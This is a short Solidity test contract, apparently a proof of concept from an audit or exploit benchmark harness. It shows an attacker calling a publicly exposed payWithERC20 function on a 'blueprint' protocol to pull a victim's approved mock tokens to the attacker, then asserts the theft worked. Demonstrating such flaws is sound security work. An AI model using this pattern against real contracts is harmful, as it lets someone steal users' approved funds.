// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_406_L07_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        // Admin configures the payment token (normal protocol setup)
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim holds tokens and approves the protocol (normal setup)
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), 1000e18);

        // Attacker calls the publicly exposed payWithERC20 directly,
        // pulling the victim's approved tokens to the attacker.
        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), 1000e18, VICTIM, ATTACKER);

        assertEq(mockToken.balanceOf(ATTACKER), 1000e18, "attacker did not steal victim tokens");
    }
}
